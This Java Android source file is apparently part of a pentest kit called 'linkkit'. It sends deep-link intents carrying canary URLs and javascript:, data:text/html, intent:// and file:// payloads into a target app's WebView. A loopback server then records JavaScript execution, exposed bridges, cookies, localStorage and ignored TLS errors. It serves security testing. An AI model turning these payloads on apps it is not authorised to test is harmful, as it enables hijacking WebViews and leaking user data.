package dev.linkkit;

import android.app.Activity;
import android.app.AlertDialog;
import android.content.ActivityNotFoundException;
import android.content.Intent;
import android.graphics.Color;
import android.net.Uri;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.util.Log;
import android.view.Gravity;
import android.view.ViewGroup;
import android.widget.EditText;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;

import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Date;
import java.util.Locale;

/**
 * Vetor 2 — sondagem de WebView do alvo.
 *
 * O kit sobe um servidor HTTP so' em 127.0.0.1, que entrega uma pagina canaria.
 * O testador escolhe (ou monta) uma URI que o alvo aceite para carregar em
 * WebView — normalmente um deep link do tipo ?url= — e o kit dispara esse
 * intent com a URL canaria. O que o servidor registrar responde: o alvo
 * carregou conteudo do atacante? executou o JavaScript? expoe algum bridge
 * (addJavascriptInterface)? A pagina tambem anota o User-Agent, cookie,
 * localStorage e se o WebView seguiu um intent://.
 */
public class WebViewProbeActivity extends Activity {

    private static final String TAG = "POC-WEBVIEW";

    private LocalServer server;
    private EditText uri;
    private TextView status;
    private TextView alvoView;
    private LinearLayout logBox;
    private TextView logVazio;
    private TextView send;
    private ScrollView scroll;

    private final SimpleDateFormat hora = new SimpleDateFormat("HH:mm:ss", Locale.US);
    private final Handler ui = new Handler(Looper.getMainLooper());

    private String pkgAlvo;
    private ArrayList<String> cats;

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);

        pkgAlvo = getIntent().getStringExtra("pkg");
        if (pkgAlvo == null || pkgAlvo.isEmpty()) {
            pkgAlvo = ManagerActivity.alvoPkg(this);
        }
        cats = getIntent().getStringArrayListExtra("cats");

        scroll = new ScrollView(this);
        scroll.setBackground(Ui.screenBg());
        scroll.setFillViewport(true);

        LinearLayout raiz = Ui.column(this);
        int pad = Ui.dp(this, 16);
        raiz.setPadding(pad, Ui.dp(this, 16), pad, Ui.dp(this, 28));

        raiz.addView(Ui.topBar(this, "WebView probe", "target loads the kit's canary page"));

        // ---- cartao de status ----
        LinearLayout st = Ui.card(this, Ui.SURFACE, Ui.STROKE);
        st.addView(Ui.caption(this, "target"));
        alvoView = Ui.text(this, "", 14, Ui.TEXT, true);
        st.addView(alvoView);
        status = Ui.mono(this, "", 11, Ui.WARN);
        status.setPadding(0, Ui.dp(this, 6), 0, 0);
        st.addView(status);
        LinearLayout.LayoutParams stlp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        stlp.topMargin = Ui.dp(this, 16);
        raiz.addView(st, stlp);

        // ---- URI template ----
        TextView sec = Ui.caption(this, "uri the target accepts");
        sec.setPadding(Ui.dp(this, 2), Ui.dp(this, 18), 0, Ui.dp(this, 8));
        raiz.addView(sec);

        uri = Ui.input(this, "myapp://host/web?url=", true, true);
        raiz.addView(uri);

        LinearLayout botoes = new LinearLayout(this);
        botoes.setOrientation(LinearLayout.HORIZONTAL);
        LinearLayout.LayoutParams blp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        blp.topMargin = Ui.dp(this, 10);
        botoes.setLayoutParams(blp);

        TextView add = Ui.secondary(this, "Add ?url=canary", this::acrescentarCanario);
        LinearLayout.LayoutParams alp = new LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f);
        alp.rightMargin = Ui.dp(this, 8);
        botoes.addView(add, alp);

        send = Ui.primary(this, "Send to target", this::disparar);
        botoes.addView(send, new LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f));
        raiz.addView(botoes);

        TextView payload = Ui.ghost(this, "Put a scheme payload in the url parameter  ▾", this::menuPayload);
        LinearLayout.LayoutParams plp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        plp.topMargin = Ui.dp(this, 4);
        raiz.addView(payload, plp);

        // ---- log ----
        LinearLayout headLog = new LinearLayout(this);
        headLog.setOrientation(LinearLayout.HORIZONTAL);
        headLog.setGravity(Gravity.CENTER_VERTICAL);
        headLog.setPadding(Ui.dp(this, 2), Ui.dp(this, 22), 0, Ui.dp(this, 8));
        TextView secLog = Ui.caption(this, "what came back");
        headLog.addView(secLog, new LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f));
        headLog.addView(Ui.ghost(this, "Clear", this::limpar));
        raiz.addView(headLog);

        LinearLayout logCard = Ui.card(this, Ui.SURFACE, Ui.STROKE_SOFT);
        logCard.setPadding(Ui.dp(this, 14), Ui.dp(this, 12), Ui.dp(this, 14), Ui.dp(this, 12));

        logVazio = Ui.mono(this, "no hits yet — send the canary to the target", 12, Ui.TEXT_3);
        logCard.addView(logVazio);

        logBox = Ui.column(this);
        logCard.addView(logBox);
        scroll.addView(raiz);

        raiz.addView(logCard);

        setContentView(scroll);

        String modelo = getIntent().getStringExtra("uri");
        if (modelo != null) {
            uri.setText(modelo);
        }

        String lbl = ManagerActivity.alvoLabel(this);
        if (pkgAlvo == null || pkgAlvo.isEmpty()) {
            alvoView.setText("(none — pick one in the manager)");
        } else if (lbl != null && !lbl.isEmpty() && pkgAlvo.equals(ManagerActivity.alvoPkg(this))) {
            alvoView.setText(lbl + "  ·  " + pkgAlvo);
        } else {
            alvoView.setText(pkgAlvo);
        }

        iniciarServidor();
    }

    private void iniciarServidor() {
        try {
            String html = lerAsset("canary.html");
            server = new LocalServer(html);
            int p = server.start(hit -> ui.post(() -> mostrarHit(hit)));
            String extra = "";
            try {
                InputStream ks = getAssets().open("selfsigned.p12");
                try {
                    server.startTls(ks, hit -> ui.post(() -> mostrarHit(hit)));
                } finally {
                    ks.close();
                }
                extra = "\nTLS canary   " + server.tlsUrl() + "  (self-signed)";
            } catch (Throwable t) {
                Log.w(TAG, "TLS server did not start: " + t);
            }
            status.setText("canary server  " + server.url() + "  (loopback only)" + extra);
            status.setTextColor(Ui.WARN);
        } catch (Throwable t) {
            status.setText("could not start the loopback server: " + t);
            status.setTextColor(Ui.BAD);
        }
    }

    private String lerAsset(String nome) throws Exception {
        InputStream in = getAssets().open(nome);
        try {
            ByteArrayOutputStream bo = new ByteArrayOutputStream();
            byte[] buf = new byte[4096];
            int n;
            while ((n = in.read(buf)) > 0) {
                bo.write(buf, 0, n);
            }
            return new String(bo.toByteArray(), "UTF-8");
        } finally {
            in.close();
        }
    }

    private void acrescentarCanario() {
        if (server == null) {
            aviso("The loopback server is not running.");
            return;
        }
        String t = uri.getText().toString().trim();
        if (t.isEmpty()) {
            t = "http://127.0.0.1/";
        }
        int q = t.indexOf('?');
        String base = q >= 0 ? t.substring(0, q) : t;
        uri.setText(base + "?url=" + Uri.encode(server.url()));
    }

    private void menuPayload() {
        if (server == null) {
            aviso("The loopback server is not running.");
            return;
        }
        final String[] ops = {
                "javascript: — beacon if the WebView runs it",
                "data:text/html — beacon if the WebView loads it",
                "https:// self-signed — beacon if SSL errors are ignored",
                "file:// — blind, no beacon",
                "intent:// — blind, no beacon"
        };
        Ui.sheet(this, "?url= payload", ops, which -> {
            String url;
            switch (which) {
                case 0:
                    url = "javascript:location.href='" + server.beacon("jsurl") + "'";
                    break;
                case 1:
                    url = "data:text/html,<script>location.href='" + server.beacon("dataurl") + "'</script>";
                    break;
                case 2:
                    if (server.tlsUrl() == null) {
                        aviso("TLS listener is not running.");
                        return;
                    }
                    url = server.tlsUrl();
                    break;
                case 3:
                    url = "file:///sdcard/linkkit-probe-nonexistent";
                    break;
                default:
                    url = "intent://linkkit-probe#Intent;action=android.intent.action.VIEW;end";
                    break;
            }
            colocarUrl(url);
        });
    }

    private void colocarUrl(String payload) {
        String t = uri.getText().toString().trim();
        if (t.isEmpty()) {
            t = "http://127.0.0.1/";
        }
        int q = t.indexOf('?');
        String base = q >= 0 ? t.substring(0, q) : t;
        uri.setText(base + "?url=" + Uri.encode(payload));
        linha("PAYLOAD", payload, Ui.WARN);
    }

    private void disparar() {
        String t = uri.getText().toString().trim();
        if (t.isEmpty()) {
            aviso("Type or fill a URI first.");
            return;
        }
        if (pkgAlvo == null || pkgAlvo.isEmpty()) {
            aviso("Pick a target in the manager first.");
            return;
        }
        if (server == null) {
            iniciarServidor();
        }
        Intent i = new Intent(Intent.ACTION_VIEW, Uri.parse(t));
        i.setPackage(pkgAlvo);
        ArrayList<String> use = cats;
        if (use == null || use.isEmpty()) {
            use = new ArrayList<>();
            use.add(Intent.CATEGORY_DEFAULT);
        }
        for (String c : use) {
            i.addCategory(c);
        }
        try {
            startActivity(i);
            Log.i(TAG, "sent " + t + " to " + pkgAlvo + " cats=" + use);
            linha("SENT", t + "  →  " + pkgAlvo, Ui.TEXT_2);
        } catch (ActivityNotFoundException ex) {
            aviso("Nothing in " + pkgAlvo + " matched " + t + " with categories " + use + ".\n\n" + ex);
        } catch (Throwable ex) {
            aviso("Could not send " + t + ":\n" + ex);
        }
    }

    private void mostrarHit(LocalServer.Hit h) {
        String ev = q(h.query, "ev");
        String d = Uri.decode(q(h.query, "d"));
        if ("loaded".equals(ev)) {
            if (h.tls) {
                linha("LOADED", "over HTTPS with a SELF-SIGNED certificate — the target WebView ignored the TLS error (proceed)", Ui.BAD);
            } else {
                linha("LOADED", "the target WebView requested the canary page", Ui.GOOD);
            }
            linha("UA", h.ua, Ui.TEXT_3);
        } else if ("js".equals(ev)) {
            linha("JS", "JavaScript executed in the target WebView", Ui.GOOD);
        } else if ("bridges".equals(ev)) {
            linha("BRIDGES", (d == null || d.isEmpty()) ? "(none found)" : d, (d == null || d.isEmpty()) ? Ui.TEXT_2 : Ui.WARN);
        } else if ("cookie".equals(ev)) {
            linha("COOKIE", (d == null || d.isEmpty()) ? "(none)" : d, Ui.TEXT_2);
        } else if ("storage".equals(ev)) {
            linha("STORAGE", "localStorage " + d, "blocked".equals(d) ? Ui.TEXT_2 : Ui.GOOD);
        } else if ("schema".equals(ev)) {
            String kind = "dataurl".equals(d) ? "data:text/html" : "javascript:";
            linha("EXECUTED", "the injected " + kind + " payload ran inside the target WebView (beacon: " + d + ")", Ui.BAD);
        } else if ("intent".equals(ev)) {
            linha("INTENT", "page navigated to intent:// — watching the heartbeat", Ui.WARN);
            final int marca = server == null ? 0 : server.hits.size();
            ui.postDelayed(() -> {
                if (server != null && server.hits.size() <= marca) {
                    linha("INTENT", "heartbeat stopped: the target WebView followed intent:// and left the page", Ui.BAD);
                } else {
                    linha("INTENT", "heartbeat still alive: the WebView ignored intent://", Ui.GOOD);
                }
            }, 2500);
        } else if ("alive".equals(ev)) {
            linha("alive", "#" + d, Ui.TEXT_3);
        } else {
            linha(ev, d == null ? "" : d, Ui.TEXT_2);
        }
        scroll.post(() -> scroll.fullScroll(ScrollView.FOCUS_DOWN));
    }

    private void linha(final String chave, final String valor, int cor) {
        if (logVazio.getVisibility() == android.view.View.VISIBLE) {
            logVazio.setVisibility(android.view.View.GONE);
        }
        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        row.setPadding(0, Ui.dp(this, 5), 0, Ui.dp(this, 5));

        TextView k = Ui.mono(this, chave, 11, cor);
        k.setTypeface(android.graphics.Typeface.DEFAULT_BOLD);
        LinearLayout.LayoutParams klp = new LinearLayout.LayoutParams(Ui.dp(this, 72), ViewGroup.LayoutParams.WRAP_CONTENT);
        row.addView(k, klp);

        TextView v = Ui.mono(this, hora.format(new Date()) + "  " + valor, 11, Ui.TEXT);
        v.setLineSpacing(Ui.dp(this, 1), 1f);
        row.addView(v, new LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f));

        logBox.addView(row);
    }

    private void limpar() {
        if (server != null) {
            server.clear();
        }
        logBox.removeAllViews();
        logVazio.setVisibility(android.view.View.VISIBLE);
    }

    private static String q(String query, String key) {
        if (query == null || query.isEmpty()) {
            return "";
        }
        for (String p : query.split("&")) {
            int e = p.indexOf('=');
            String k = e >= 0 ? p.substring(0, e) : p;
            if (k.equals(key)) {
                return e >= 0 ? p.substring(e + 1) : "";
            }
        }
        return "";
    }

    private void aviso(String s) {
        new AlertDialog.Builder(this)
                .setTitle("WebView probe")
                .setMessage(s)
                .setPositiveButton("OK", null)
                .show();
    }

    @Override
    protected void onDestroy() {
        if (server != null) {
            server.stop();
        }
        super.onDestroy();
    }
}
